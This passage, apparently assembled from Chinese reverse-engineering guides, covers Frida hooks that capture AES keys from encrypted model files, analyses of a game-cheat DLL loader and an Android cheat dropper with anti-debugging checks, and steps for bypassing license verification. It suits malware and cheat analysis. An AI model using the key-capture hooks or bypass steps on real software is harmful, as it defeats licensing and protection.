- Use `module.enumerateExports()` and iterate to find exports
- `Memory.scan()` with hex string patterns works but can be slow on large DLLs (>50MB)
- `Memory.patchCode()` requires the callback pattern — cannot write directly

<!-- from model-decryption-key-capture.md -->
# 模型/数据文件解密密钥运行时捕获

## 触发条件

目标程序包含加密的模型/数据文件（如 `.aes`、`.enc`、`.bin`），静态分析无法提取密钥时加载本文档。

## 问题特征

```
256.aes: 22,333,843 bytes, first 32: 6b52da8e17a3db08080ae231f99f896a567708f50b602304218a628a802f98cb
320.aes: 22,341,403 bytes, first 32: 6b52da8e17a3db08080ae231f99f896a567708f503272304218a628a802f98cb
```

- 文件很大（>10MB），头部一致，高熵（~7.9）
- 不是已知格式（非 ZIP/ONNX/protobuf 直接可见）
- 静态分析 DLL 找不到密钥（密钥隐藏在混淆代码或运行时派生）

## 密钥分离原则

**同一程序可能包含多组独立 AES 密钥：**

| 用途 | 密钥长度 | 调用频率 | 触发时机 |
|------|---------|---------|---------|
| License 通信 | 128-bit | 频繁 | 每次网络请求 |
| 配置加密 | 128/256-bit | 中等 | 读写配置时 |
| **模型/数据解密** | 256-bit | **极少（1-2次）** | **加载模型时** |

Hook `AES_set_encrypt_key` 会捕获所有调用。根据以下特征区分：
- **密钥长度**：数据解密通常用 256-bit
- **调用时机**：仅在用户点击"加载模型"时出现
- **输入大小**：加密调用后紧跟大量数据处理

## 分步捕获策略

### Step 1: Minimal Hook（验证目标 API 可达）

先用最小脚本确认 OpenSSL 是否被使用：

```javascript
// gh_key_only.js - 极简版，只 hook 关键函数
var base = null;
Process.enumerateModules().forEach(function(m) {
    if (m.path.indexOf("TARGET_DLL") !== -1) base = m.base;
});

// Apply any bypass first (silent)
// Memory.patchCode(...)

function findExp(dll, name) {
    try {
        var mod = Process.findModuleByName(dll);
        if (!mod) return null;
        var e = mod.enumerateExports();
        for (var i = 0; i < e.length; i++) if (e[i].name === name) return e[i].address;
    } catch(ex) {}
    return null;
}

// Hook AES_set_encrypt_key
var aesKey = findExp("libcrypto-1_1-x64.dll", "AES_set_encrypt_key");
if (aesKey) {
    Interceptor.attach(aesKey, {
        onEnter: function(args) {
            var bits = args[1].toInt32();
            var k = new Uint8Array(args[0].readByteArray(bits / 8));
            console.log("[AES KEY] bits=" + bits + " " + 
                Array.from(k).map(b => ("0"+b.toString(16)).slice(-2)).join(""));
        }
    });
}

// Hook EVP_CipherInit_ex (captures key + iv)
var evpCipher = findExp("libcrypto-1_1-x64.dll", "EVP_CipherInit_ex");
if (evpCipher) {
    Interceptor.attach(evpCipher, {
        onEnter: function(args) { this.key = args[2]; this.iv = args[3]; },
        onLeave: function(retval) {
            if (retval.toInt32() >= 0) {
                if (!this.key.isNull()) {
                    var k = new Uint8Array(this.key.readByteArray(32));
                    console.log("[MODEL KEY] " + 
                        Array.from(k).map(b => ("0"+b.toString(16)).slice(-2)).join(""));
                }
                if (!this.iv.isNull()) {
                    var v = new Uint8Array(this.iv.readByteArray(16));
                    console.log("[MODEL IV] " + 
                        Array.from(v).map(b => ("0"+b.toString(16)).slice(-2)).join(""));
                }
            }
        }
    });
}
```

```bash
frida -p <PID> -l gh_key_only.js 2>&1
```

**然后让用户执行触发操作**（如点击"加载模型"）。

### Step 2: 如果 Minimal Hook 无输出 → Full Crypto Hook

如果 Step 1 完全无输出，可能加解密不走 OpenSSL。换装全量 hook：

```javascript
// gh_full_crypto.js - 全量 hook
var evpFuncs = [
    "EVP_CipherInit_ex", "EVP_CipherInit", "EVP_CipherUpdate", "EVP_CipherFinal_ex",
    "EVP_DecryptInit_ex", "EVP_DecryptInit", "EVP_DecryptUpdate", "EVP_DecryptFinal_ex",
    "EVP_EncryptInit_ex", "EVP_EncryptInit", "EVP_EncryptUpdate", "EVP_EncryptFinal_ex",
    "EVP_BytesToKey", "EVP_CIPHER_CTX_new", "EVP_CIPHER_CTX_reset"
];

evpFuncs.forEach(function(name) {
    var addr = findExp("libcrypto-1_1-x64.dll", name);
    if (addr) {
        Interceptor.attach(addr, {
            onEnter: function(args) {
                this.name = name;
                this.args2 = args[2]; // key
                this.args3 = args[3]; // iv
            },
            onLeave: function(retval) {
                var msg = "[EVP] " + this.name + " ret=" + retval.toInt32();
                if (!this.args2.isNull()) {
                    var k = new Uint8Array(this.args2.readByteArray(32));
                    msg += " key=" + Array.from(k).map(b => ("0"+b.toString(16)).slice(-2)).join("");
                }
                if (!this.args3.isNull()) {
                    var v = new Uint8Array(this.args3.readByteArray(16));
                    msg += " iv=" + Array.from(v).map(b => ("0"+b.toString(16)).slice(-2)).join("");
                }
                console.log(msg);
            }
        });
    }
});

// Also hook memory allocations to detect model loading
var va = Module.findExportByName("kernel32.dll", "VirtualAlloc");
if (va) {
    Interceptor.attach(va, {
        onEnter: function(args) { this.size = args[2].toInt32(); },
        onLeave: function(retval) {
            if (this.size > 1000000) {
                console.log("[MEM] VirtualAlloc size=" + this.size + " addr=" + retval);
            }
        }
    });
}
```

### Step 3: 如果 EVP Hook 全部 0 输出 → 自定义加密

说明程序使用自定义加密算法（非 OpenSSL）。排查方向：

1. **搜索 dll 中的字符串** 查找加密相关常量（ChaCha20 的 "expand 32-byte k"、Salsa20 等）
2. **搜索 MMX/SSE/AVX 指令** 常量（`0x9e3779b9` for TEA/XXTEA、`0x61707865` for ChaCha）
3. **dump 解密后的内存**：让模型加载完成，然后 dump 进程内存搜索 ONNX 签名

### Step 4: 内存 Dump 解密后的数据

当密钥捕获失败时，可选的 fallback 方案：

```javascript
// 1. 等模型加载完成
// 2. 在内存中搜索 ONNX 签名 (protobuf 0x08 或 PK for zip)
Memory.scan(Process.enumerateModules()[0].base, 
    Process.enumerateModules()[0].size, 
    '08 00 00 00 0a 08', { // protobuf: field 1 varint, field 2 len
    onMatch: function(addr, size) {
        console.log("[ONNX] Found at " + addr);
        // dump from addr to file
    }
});
```

## Frida 17.x 兼容性

```javascript
// Windows Frida 17.x: findExportByName 报 TypeError
// 必须用 enumerateExports 遍历
function findExp(dll, name) {
    try {
        var mod = Process.findModuleByName(dll);
        if (!mod) return null;
        var e = mod.enumerateExports();
        for (var i = 0; i < e.length; i++) if (e[i].name === name) return e[i].address;
    } catch(ex) {}
    return null;
}
```

## Pitfalls

| 问题 | 原因 | 解决 |
|------|------|------|
| EVP hook 全部 0 输出 | 加解密不走 OpenSSL | 检查其他加密库（libgcrypt、NSS、CNG），或自定义实现 |
| 抓到 AES-128 但解不开模型 | 抓到的是 license 通信密钥 | 等待加载操作触发，捕获 256-bit 密钥 |
| 加载操作触发时 hook 不输出 | 解密在 DLL 初始化时已完成 | 需要更早 attach（spawn 而非 attach） |
| 多个密钥全像随机数 | 密钥本身是派生值（KDF 输出） | 追踪 `EVP_BytesToKey` / `PKCS5_PBKDF2_HMAC` 的输入 |
| Frida 抓到的密钥是正确的但解密失败 | 使用了错误的算法/模式（如 CTR vs CBC） | 同时捕获 algorithm 参数（`EVP_CIPHER_CTX_set_padding`） |
| Hook 导致进程崩溃 | 脚本异常积累 | 用 minimal hook 开始，逐个添加目标函数 |
| DLL 卸载后 hook 失效 | 目标进程重启或 DLL 被卸载 | 重新注入 loader 后重装 hook，检查新 PID |
| VirtualAlloc hook 报 TypeError | Frida 17.x 参数索引变更 | Windows: size = args[1]（不是 args[2]） |
| 全量 hook 脚本导致 DLL 找不到 | 脚本异常导致 Frida 会话崩溃 | try/catch 包裹每个 hook，避免一个失败全部崩溃 |
| 点"加载模型"后 0 输出 | 解密走的是自定义算法（非 OpenSSL） | 搜索 ChaCha20/TEA/XTEA 常量，或等加载完 dump 内存 |

## 实战案例

**案例: GH_Rec_AIMBOT.dll (网易云 future.exe loader)**

```
环境: 网易云音乐 + GH_Loader (自定义 XOR + AES-256)
模型: 256.aes (21.3MB), 320.aes (21.3MB)
加密: AES-256, 密钥嵌入 DLL 混淆代码
捕获: 
  1. 先用 minimal hook (AES_set_encrypt_key + EVP_CipherInit_ex)
  2. 捕获 license 通信 AES-128 密钥（频繁出现）
  3. 需要用户点击"加载模型"触发数据解密
  4. 捕获 256-bit 密钥
```

## 可复用脚本

- `scripts/frida_model_key_capture.js` — 一键捕获所有 EVP 调用
- `scripts/frida_dump_after_load.js` — 等加载完成后 dump 内存

<!-- from native-casebook.md -->
# Native 逆向案例与流程

> 从 secplan methodology 提取的通用逆向流程与实战案例，去掉工具环境配置与框架引用。读完自行判断，非硬性规则。

## 通用逆向流程

```
1. 文件识别
   file target                      # 识别类型 (ELF/PE/Mach-O)
   readelf -h target.elf            # ELF 头（Windows 上可能是 pyelftools 的 readelf.py）

2. 字符串搜索
   # Windows 常无 binutils strings：用 Python / r2 替代
   python -c "import re,sys; d=open(sys.argv[1],'rb').read(); print('\n'.join(m.decode('ascii','ignore') for m in re.findall(rb'[\x20-\x7e]{4,}', d) if b'keyword' in m.lower()))" target
   rafind2 -s "keyword" target      # r2 工具链

3. IDA Pro 静态分析 (首选)
   # GUI（人机）
   # 自动化：IDA headless 批处理（禁止 idat -A）

4. Ghidra 静态分析 (开源替代)

5. Patch 验证
   # IDA: Patch → Patch program → Apply patches
   # r2 (备选): r2 -q -c 's 0xADDR; wa b 0xTARGET; w -' target
```

### PE Loader/DLL 注入分析（实战经验）

导入 `CreateRemoteThread` + `WriteProcessMemory` + `FindResourceW` → 资源提取型 DLL 注入器。

#### 分析流程

1. **资源提取**：Python struct 解析 PE 资源目录，提取 RCDATA 节
2. **XOR 解密**：追踪 `FindResourceW→LoadResource→解密函数` 调用链，提取密钥和变换算法
3. **内存 Dump**：Frida 逐 4KB dump 注入的 DLL，修正节表（RawOffset=RVA, RawSize=VirtSize）
4. **验证定位**：字符串引用追踪 LEA [rip+disp32]，找到 `test al,al / je` 分支
5. **Bypass**：patch 标志位（不是 patch 跳转！），NOP 路由条件，修改响应模板
6. **密钥捕获**：hook OpenSSL/BCrypt 时注意区分多组密钥（license 用 vs 数据解密用），根据调用时机和密钥长度判断



## 实战案例：GH_Loader (netease_future.exe)

**案例背景**: 网易云 AI 自瞄辅助 loader，64MB PE，.rsrc 节占 64.5MB，注入 cloudmusic.exe。

**反调试特征**: 任何 Frida attach 后 9090 端口停止监听，循环崩溃。

**完整分析记录**（`gh-loader-anti-frida-case.md`）：

| 阶段 | 方向 | 结果 |
|------|------|------|
| 资源提取 | Python struct 解析 PE 资源目录 | 找到 RCDATA/100 (22MB DLL) + RCDATA/101 (42MB 归档) |
| 密钥追踪 | 反汇编找 XOR 密钥加载 | `movups` + `movabs` 提取 24 字节密钥 |
| 解密验证 | XOR-24 有状态变换 | 解密后不是 PE，说明密钥可能被捕获时已过变换 |
| 归档解析 | Resource 101 结构分析 | 发现明文归档包含 ONNX 模型 + AES-256 加密模型 |

### XOR-24 有状态算法详解

```python
key = bytearray(initial_key)  # 24 bytes from .rdata
def decrypt_byte(i):
    for j in range(24):
        key[j] = (0x25 - key[j] * 0x53) & 0xFF
    return encrypted[i] ^ key[i % 24]
```

**关键**: 每解密一字节，全部 24 节密钥都变换一次（不是只变换当前使用的字节）。



## 加壳二进制分析决策树

以下旧案例路径仅记录当时可用的观察点，不能作为当前样本的通用决策树。实际分流以 `protection-detection-methodology.md` → `packer-handling.md` 为准：先验证目标可见性、结构/写后执行证据与观测器，再选择局部静态或受控动态；本节命令只能在有相应证据且保留原样的副本上使用。

```
拿到加壳二进制后:
  1. 检测保护器类型
     strings target | grep -iE 'TUSI|UPX|VMProtect|Themida|OLLVM|VMP'
     xxd -s 0xBE -l 32 target        # ELF header padding 区域
     strings target | tail -20         # 文件末尾 trailer
     # PE 快速检测 VMP：检查节名
     python -c "
     import struct
     with open('target', 'rb') as f:
         data = f.read()
     pe = struct.unpack_from('<I', data, 0x3C)[0]
     n = struct.unpack_from('<H', data, pe+6)[0]
     magic = struct.unpack_from('<H', data, pe+0x18)[0]
     off = pe + 0x18 + (0xF0 if magic==0x20b else 0xE0)
     for i in range(n):
         name = data[off+i*40:off+i*40+8].rstrip(b'\x00').decode('ascii','ignore')
         if name in ('.winlice','.boot','.vmp0','.vmp1'):
             print(f'VMProtect candidate: section {name}')
     "

  2. 以下是个案中的旧选项，不能仅凭签名自动选策略
     ┌─ 标准 UPX (签名 "UPX!")
     │  → upx -d target
     │  → 失败保留输出并核对布局/版本；不要改签名硬试
     │
     ├─ TUSI-ObfuscatorClang (签名 "UPX_BySpra", 文件末尾有 "TUSI-Obfus")
     │  → 此案例静态解包未成功；当前变体需重新验证
     │  → 若目标代码不可见且证实写后执行，可校准 /dev/shm + write 观察点
     │  → 参考 bypass-case-tusi-netease.md
     │
     ├─ VMProtect (PE 节含 `.winlice` + `.boot`，或 ELF 含 `.vmp0`/`.vmp1`)
     │  → 先确认目标函数是否可静态定位，局部 VM 不意味着所有代码加密
     │  → 若不可见，记录目标与可判分预测，再评估受控动态
     │  → 2 步内必须做出策略选择，不要在静态分析上反复尝试
     │  → 策略选择：
     │    1. 有 GUI 服务器 → Frida spawn + pywinauto UIA 交互（见 vmp-pe-frida-windows.md）
     │    2. 无 GUI 服务器 → 让用户本地抓包(Fiddler/Charles)或 x64dbg
     │    3. 判断验证类型：netstat + ipconfig /displaydns → 网络 vs 离线
     │    4. 离线验证 → Frida 内存扫描找验证字符串 → x64dbg 内存断点追溯
     │  → 某些路径可能绕开 API hook；用正对照校准覆盖，不从无事件推出不存在
     │  → 参考 vmp-pe-frida-windows.md（PE 实战）和 vmp-elf-protection.md（ELF 架构）
     │
     ├─ Themida / Enigma / Obsidium
     │  → 先核查目标可见性与实际变换，再选观察手段
     │
     └─ OLLVM (控制流平坦化)
        → IDA/Ghidra + 反混淆脚本

  3. 如果是卡密验证，再检查:
     rafind2 -s "--skip" target         # 调试后门参数
     rafind2 -s "--debug" target
     rafind2 -s "--no-auth" target
     → 有则零成本绕过，无则继续分析

  4. ADRP+ADD 搜索不到关键字符串？
     → 可能并非标准 ADRP+ADD 引用，也可能目标代码尚未加载；需交叉验证
     → 个案中曾见运行时加载的 shellcode，不可由搜索失败直接断定
     → 特征: dec-v2/dec-v3 前缀字符串、shellcode 指针、/proc/pid/mem
     → 转 Frida 动态分析: hook connect/sendto 拦截验证请求
```



## 大文件（>10MB）分析

```
问题: IDA/Ghidra 的自动分析在大二进制上较慢
解决: 用字符串搜索替代全量分析

步骤:
  strings -n 8 "关键字符串" target    # 定位字符串地址
  objdump -d -j .text target       # 直接看 .text 节
  避免: 在 IDA/Ghidra 上跑全量 auto analysis (可先取消勾选)
```



## 绕过与Patch优先级

```
优先级:
  1. 找启动参数（--skip-auth / --debug / --no-auth）
     → 搜索字符串表中的 "--" 开头字符串
     → 搜索 strcmp/strncmp 调用集群
     → 如果存在 → 零成本绕过

  2. 找条件分支跳过验证
     → 找到验证函数的调用点
     → 找调用前的条件判断（cbz/tbz/tbnz）
     → 把条件跳转改为无条件跳转（b target）

  3. 替换函数体
     → 仅在前两种不可行时使用
     → 需要完全理解调用约定和寄存器用途
     → 风险高，容易crash
```

<!-- from native-principles.md -->
# Native / 二进制逆向核心原则

> 从 secplan 领域编排器提取的通用方法论，去掉了任务编排与框架运行时引用。读完自行判断，非硬性规则。

## 逆向分析核心原则

1. **按问题选择粒度** — 需要业务行为就找输入/输出链；需要保护机制就逆向实际变换，不以某个壳名代替证据
2. **先定目标再定策略** — 局部观察、静态切片、受控运行或恢复字节，以能回答目标且可复核的最小实验优先
3. **该吃苦时吃苦，找到规律就切换** — 一旦发现规律或模式，立即用聪明办法
4. **签名只用于候选定位** — 已知模式也要验证本构建布局、适用工具及其结果
5. **分析算法如何实现不是目的，得出正确的结果才是目的** — 优先用模拟执行得出结果
6. **假设必须验证** — 静态可核对时不强制运行；动态必要时要有隔离、监测自检与可区分预测

## 通用约束

- **禁止编造结论**：分析结果必须区分「事实」（来自数据库/工具输出）和「推测」（AI 推理，标注置信度）
- **禁止作弊式验证**：不得用自己重实现代码验证自己重实现结果
- **数据库保护**：修改操作前预览，锁定时立即退出，不执行可能损坏数据库的操作
- **超时与中断**：无人值守工具超时后终止并分析日志；被用户中断后先反思方向，不盲目重试
- 工作区只处理本地采集物与隔离 fixture；本地样本与隔离靶机不受此限


- **IDA headless 局限**：`idat -A` 在 IDA Standard 许可证下会报 `Cannot continue without a valid license`；无人值守 headless 改用 IDAPython 脚本 + IDA 库加载，避免依赖 GUI 会话。

## 技术选型决策

- 不要执着 Python，什么技术栈适合就用什么
- 计算密集型（>10s）→ C/C++
- 算法验证 → Unicorn
- 性能不确定 → Python 原型 → 转 C
- 静态分析 15 分钟无进展 → 切换动态分析

<!-- from nbg-android-shellcode-case.md -->
# NBG 案例：Android ARM64 Shellcode + 卡密保护 + 腾讯游戏外挂

## 目标

- 文件：NBG.sh (3.1MB shell script)
- 最终 payload：ELF64 AArch64 Android (4.23MB)
- 类型：腾讯游戏外挂工具 (RFTools)，卡密保护
- 目标游戏：和平精英、王者荣耀、使命召唤手游等 20+ 款腾讯游戏

## 分析链

```
NBG.sh
  ├─ Lines 1-6: 注释 + find/rm 删除 32 位哈希文件
  ├─ Line 7: Shell dropper (root 检查, 随机路径, chmod 123, 0.5s 自删除, exit 127)
  └─ Lines 8+: Gzip Layer 1
       └─ Shell 代码副本 + Gzip Layer 2
            └─ Shell 代码副本 + Gzip Layer 3
                 └─ ELF64 AArch64 Android (4.23 MB)
```

## ELF 结构

| 属性 | 值 |
|------|-----|
| 格式 | ELF64 ET_DYN (PIE), stripped |
| 架构 | AArch64 (ARM64) |
| 解释器 | `/system/bin/linker64` (Android) |
| 入口点 | `0x320050` (RWX shellcode) |
| RWX 段 | `0x320000`, 1.21 MB |
| DT_NEEDED | libc.so, libm.so, libdl.so, liblog.so, libandroid.so, libicu*.so |
| dlopen 目标 | libil2cpp.so, libunity.so (运行时加载) |

## RWX 段布局

```
0x320000-0x320050  零填充
0x320050-0x3268e4  阶段1: 反分析 + 解密逻辑 (明文 ARM64 shellcode)
0x3268e4-0x326930  寄存器恢复 + ret (正常退出路径)
0x326934-0x3269b0  exit 函数 (错误退出: write NBG_EXIT:XX + exit syscall)
0x3269b4-0x326a14  Cache flush 函数 (dc cvau / ic ivau)
0x326a18-0x327500  密钥派生 + XOR 解密函数
0x327500-0x327600  XOR 加密的 /proc 路径字符串
0x327600-0x327e60  解密密钥常量块
0x327e60-0x330000  阶段1 代码 (更多反分析 + 解密循环)
0x330000-0x44e7f0  阶段2: 加密 payload (1.17MB, 熵 8.00)
```

## 反分析检测链

### 直接系统调用

Shellcode 使用 `svc #0` 直接系统调用，完全绕过 libc hook：

| Syscall | 编号 | 用途 |
|---------|------|------|
| openat | 56 (0x38) | 打开 /proc 文件 |
| read | 63 (0x3f) | 读取文件内容 |
| close | 57 (0x39) | 关闭文件 |
| writev | 66 (0x42) | 写 NBG_EXIT 消息 |
| mprotect | 226 (0xe2) | 修改内存权限 |
| mmap | 222 (0xde) | 内存映射 |
| clone | 220 (0xdc) | 创建子进程 |
| exit_group | 94 (0x5e) | 退出 |

### /proc 文件扫描

XOR 0xd5 加密的检测路径：

| 路径 | 检测目的 |
|------|---------|
| `/proc/self/maps` | 扫描 "frida"/"gum"/"gadget" |
| `/proc/self/smaps` | 同上 |
| `/proc/self/status` | 检查 TracerPid (ptrace) |
| `/proc/self/fd/` | 扫描 frida 相关文件描述符 |
| `/proc/net/unix` | 扫描 frida Unix socket |
| `/proc/self/task/*/comm` | 线程名扫描 |
| `/proc/cpuinfo` | 硬件指纹 (反模拟器) |
| `/proc/uptime` | 运行时间 (反模拟器) |
| `/proc/self/auxv` | 辅助向量分析 |

### 完整性校验

0x3268cc 处: `cmp w16, w17; b.eq #0x3268e4`

计算自身代码 hash (mul+eor+ror+madd chain)，与预期值比较。任何代码修改导致 hash 不匹配 → exit。

### 字符匹配模式

逐字符 case-insensitive 比较 (orr w5, w5, #0x20 后 cmp)：

- "frida": f(0x66) r(0x72) i(0x69) d(0x64) a(0x61) — 5 个检测点
- "gum": g(0x67) u(0x75) m(0x6d) — 3 个检测点
- "gadget": g(0x67) a(0x61) d(0x64) g(0x67) e(0x65) t(0x74) — 6 个检测点
- "TracerPid": T(0x54) r(0x72) a(0x61) c(0x63) e(0x65) r(0x72) P(0x50) i(0x69) d(0x64)

## 解密算法

### XOR 字符串解密

密钥: 0xd5 (单字节)
方法: `decrypted[i] = encrypted[i] ^ 0xd5`

### 阶段2 payload 解密 (自定义流密码)

- 分块: 24 字节 (0x18)
- 密钥来源: RWX 段 0x327d00-0x327e60 内的 32-bit 常量
- 算法: mul + madd + add + eor + orr + ror chain
- 运行时状态: w10, w11, w20, w21, w26 (非静态值)
- 解密后: cache flush (dc cvau / ic ivau) → mprotect(RX) → 跳转执行

## 绕过尝试及结果

| 方案 | 结果 | 原因 |
|------|------|------|
| NOP 所有反分析条件分支 | 进程退出，payload 不解密 | 破坏了解密逻辑的控制流 |
| 篡改 /proc 路径字符串 | 进程退出 | openat 失败 → fail-closed |
| Patch exit 函数为 ret | 无限循环 | `b` 跳转无返回地址，LR 指向调用者 |
| 改名 frida-server | 仍被检测 | frida-agent-64.so (memfd) 仍含 "frida" |
| Frida spawn + 运行时 patch | 进程退出太快 | 反分析在 hook 生效前完成 |
| /proc/PID/mem dump | 0 字节 | 进程 <100ms 退出，shell 脚本太慢 |
| ptrace 拦截 openat | 无编译器 | 设备无 python/gcc |
| Frida gadget (libgadget.so) | 未测试 | gadget 含 "gadget" 字样，预期被检测 |

## 卡密验证

```
• 初始化授权组件 ... OK
• 读取本地授权 ... NONE
卡密Key > [输入任意卡密]
正在连接授权服务器...
• 在线授权 ... OK
授权通过
状态    │ License Verified
到期    │ 2038-01-19 11:14:07
设备    │ 6B7A••••••77A66A
驱动    │ 未连接 / 连接失败
```

- 任意卡密即可通过在线验证（如 "test123"）
- 验证后缓存到本地（第二次自动登录）
- 缓存位置: `/data/adb/modules/niubige/.t3card` (可删除强制重新网络验证)
- "驱动" = 虚拟管道 `/dev/virtpipe-common`, `/dev/virtpipe-render`, `/dev/virtpipe-sec`，需要目标游戏运行
- 辅助脚本 `.android_ios.sh`: IMEI 伪装、游戏 shared_prefs 修改、系统属性伪装、反检测文件清理
- Exit code 0 when driver connection fails (clean exit, not crash)

## 目标游戏包名

```
com.tencent.tmgp.pubgmhd  (和平精英)
com.tencent.tmgp.sgame    (王者荣耀)
com.tencent.tmgp.cod      (使命召唤手游)
com.tencent.KiHan          (王者荣耀国际版)
com.tencent.tmgp.ffom      (和平精英国际版)
... 共 20+ 款腾讯游戏
```

## 外挂功能 (从 .android_ios.sh 推断)

1. IMEI 伪装绕过设备封禁
2. 游戏 shared_prefs 修改 (iOS 模拟标记)
3. 虚拟管道 IPC (`/dev/virtpipe-*`) 与游戏进程通信
4. 系统属性伪装 (build fingerprint, device model 等)
5. 反检测文件清理 (ano_tmp, tdm_tmp 等)

## 使用的工具

本次分析**未使用** radare2/IDA/Ghidra，全部用 Python + 手动解析完成：

| 工具 | 用途 |
|------|------|
| Python `gzip.decompress()` | 3 层 gzip 解嵌套 |
| Python `struct.unpack_from()` | ELF header/program header/dynamic segment 解析 |
| Python `re.findall(rb'[\x20-\x7e]{6,}', data)` | 字符串提取 (替代 strings 命令) |
| Python `math.log2()` Shannon entropy | 熵值计算判断加密区域 |
| Capstone (`Cs(CS_ARCH_ARM64, CS_MODE_ARM)`) | ARM64 反汇编 |
| Python `bytes(b ^ 0xd5 for b in enc)` | XOR 字符串解密 |
| Frida 17.15.3 | spawn/attach/hook 尝试 (被反调试阻止) |
| ADB + su | 设备交互、文件推送、进程管理 |

## 网络通信 (tcpdump 抓包)

| 服务器 | 端口 | 用途 |
|--------|------|------|
| 10.4.150.125:34112 | 自定义协议 | 卡密验证 (SSH-like, 24B packets) |
| 10.4.150.12:49300 | 自定义协议 | 驱动/数据 (567B+2796B+132B encrypted) |
| 203.0.113.98:80 | HTTP | 第三方服务 |

### pcap LINUX_SLL2 解析 (Android tcpdump)

Android tcpdump 使用 LinkType 276 (LINUX_SLL2)，头 20 字节:
- offset 0: protocol_type (2B, big-endian), IPv4=0x0800
- offset 20: IP header
- TCP payload 从 ip_hdr_len + tcp_data_offset 开始

```python
proto_type = struct.unpack_from('>H', pkt, 0)[0]
if proto_type == 0x0800:  # IPv4
    ip_offset = 20
    ihl = (pkt[ip_offset] & 0x0F) * 4
    protocol = pkt[ip_offset + 9]  # 6=TCP, 17=UDP
    # TCP header at ip_offset + ihl
    # payload at ip_offset + ihl + tcp_hdr_len
```

### 卡密验证协议

```
→ POST /{hex_id} (506B): t=encrypted_token&s=encrypted_data
← 200 OK (chunked): Base64 encoded response (128B, status=ac)
→ POST /{hex_id} (506B): t=encrypted_token&s=encrypted_data
← 200 OK (chunked): Base64 encoded response (128B, status=ac)
→ POST /{hex_id} (1048B): kami=encrypted_cardkey&imei=encrypted_imei&t=...&s=...
← 200 OK (chunked): Base64 encoded response (375B, status=200)
```

375B 响应 (熵 7.42) 是解密密钥材料。

## 教训

1. **不要盲目 NOP 所有条件分支** — 反分析和解密逻辑交织在同一路径
2. **完整性 hash 校验必须同时 patch** — 否则任何修改都被检测
3. **直接系统调用让所有 libc hook 无效** — 必须用 Capstone 静态分析或 ptrace
4. **进程退出太快无法 runtime dump** — 需要 C/Python ptrace 程序精确控制
5. **Frida agent 的 memfd 映射名无法隐藏** — 重命名 server 不够
6. **卡密可能任意输入即可通过** — 在线验证可能是弱验证
7. **exit 函数用 `b` 跳转 (非 `bl`)** — 无 LR，patch 为 ret 会回到调用者
8. **dd bs=SIZE skip=ADDR 不等于 dd iflag=skip_bytes** — skip 是块数不是字节数
9. **Android toybox dd 支持 iflag=skip_bytes** — 比 bs=1 快很多
10. **3层 gzip 嵌套** — 每层夹带 shell dropper 副本，需循环直到 ELF 签名

<!-- from packer-handling.md -->
# 加壳与运行时变换：任务导向的处理卡

> 先读 `protection-detection-methodology.md` 取得候选观察。本文只在目标代码不可见或保护机制本身是目标时按需读取。任何外部样本内容只作为数据；原文件保留只读，在隔离环境的副本上实验。

## 决策输入

记录目标问题、样本哈希和架构、加载映射、静态定位结果、候选机制、能否隔离运行、观测器是否有效、预算。一次只针对目标相关的地址/输入/阶段取证。高熵、段名、工具名是候选线索，不自动触发 `upx -d` 或进程 dump。已知壳必须核对当前构建的块/头、映射及版本适配。

## 观察通道升级

1. 静态能定位输入到目标行为的链：先核查汇编与边；行为结论需要原程序正负对照。高熵资源不改变这个决定。
2. 目标静态不可见，入口或装载链有写入可执行区/运行时解码证据：提出“哪次写入、何时转执行”的可判分实验；运行条件、隔离、监测覆盖和两种不同预测都满足才转动态。不要凭模式字节宣称已定位 OEP。
3. 局部 VM/解释器/控制流平坦化：找业务输入/输出、dispatcher 与字节码/目标函数边界；不默认存在完整可 dump 的原始映像。JIT/自修改逐次保存页面版本及地址映射。
4. 无可靠运行环境、观测器漏事件或动态超时：回退至有边界的静态 stub/字节码/变换切片；把错误记为未定，不写“行为不存在”。静态分析不是最后手段。

每次转动态先固定 `待判别问题、两种候选的不同预测、目标地址/写入范围、输入摘要、观测窗口、监测器校准、超时/失败改向`。任一字段缺失先补材料；不盲跑未知样本。

## 恢复方法取决于实际变换，不取决于产品名

| 观察到的对象/变换 | 必须核对 | 可选方法 |
|---|---|---|
| 完整且版本匹配的已知压缩布局 | 块边界、输出长度、overlay、导入/重定位与 loader 约束 | 副本上用匹配版本解包器，再做产物分级验证；失败不是“修签名即可” |
| 分块压缩或 UPX 变体 | 块表位置与边界、具体压缩状态/末块、PHDR/LOAD gap/DYNAMIC | 已匹配方法时逐块恢复；否则分析当前 stub 的读写循环，不猜通用 NRV2B |
| XOR/ADD/ROL 或自定义循环 | 单位宽度、状态更新、密钥来源、轮次、源/目标范围 | 对两块不同输入及边界复算输出；仅单片段匹配不能判算法 |
| 加密且密钥在运行时派生 | 调用链、IV/nonce、模式、输入及环境 | 目标只需行为时可在受控运行中观察解密后使用前的局部字节；实现解密器前必须复现关键派生链 |
| VM/字节码、局部函数虚拟化 | dispatcher、handler、业务输入/输出 | 恢复目标语义切片；不能把 VM 字节码当作待解密 ELF |
| JIT/分层 loader | 页写入→执行时间顺序、基址及多版本映射 | 每个时间点的局部采集与 parent hash；一次快照不是最终代码全集 |

## 产物验收及退路

标注已达到的最高层级：`captured-bytes`（有时间点与映射）→ `structural`（PE/ELF 头和段、导入/重定位可解释）→ `analyzable`（独立工具定位目标逻辑）→ `loader-accepted`（目标环境成功加载）→ `behavior-replayed`（原程序与恢复产物在明确输入及负对照下可比较）。结构、运行与行为各自证明；`file` 能识别、大小变化、非空或看到几条字符串都不能证明解包完成。PE 内存 dump 可能缺 IAT，ELF 可能缺 LOAD gap/overlay；先验证映射和本任务需要的内容，不默默修复或补造。只需局部字节即可回答的问题不必构造完整可运行文件。

每次失败保留原始输出、命令参数、版本、样本与产物哈希，区分工具不兼容、布局未匹配、观测器失效、环境缺失和真实反证。相同参数无新信息不重复；改参数必须说明改变了哪个假设。没有证据时输出最小下一项采集建议。

<!-- from pe-loader-dll-injection.md -->
# PE Loader + DLL 注入逆向分析

## 触发条件

目标为 PE Loader / Dropper（大量资源嵌入）、DLL 注入器（CreateRemoteThread + LoadLibraryW）、卡密验证保护工具时加载本文档。

## 快速识别

```bash
r2 -q -c 'ii' target.exe | grep -iE 'CreateRemoteThread|WriteProcessMemory|VirtualAllocEx|FindResourceW|LoadResource'
```

导入 `CreateRemoteThread` + `WriteProcessMemory` + `FindResourceW` → 资源提取型 DLL 注入器。

## 分析流程

### Phase 1: 资源提取

PE 资源目录手工解析（不依赖工具）：

```python
import struct
with open('target.exe', 'rb') as f:
    data = f.read()

pe = struct.unpack_from('<I', data, 0x3C)[0]
n = struct.unpack_from('<H', data, pe+6)[0]
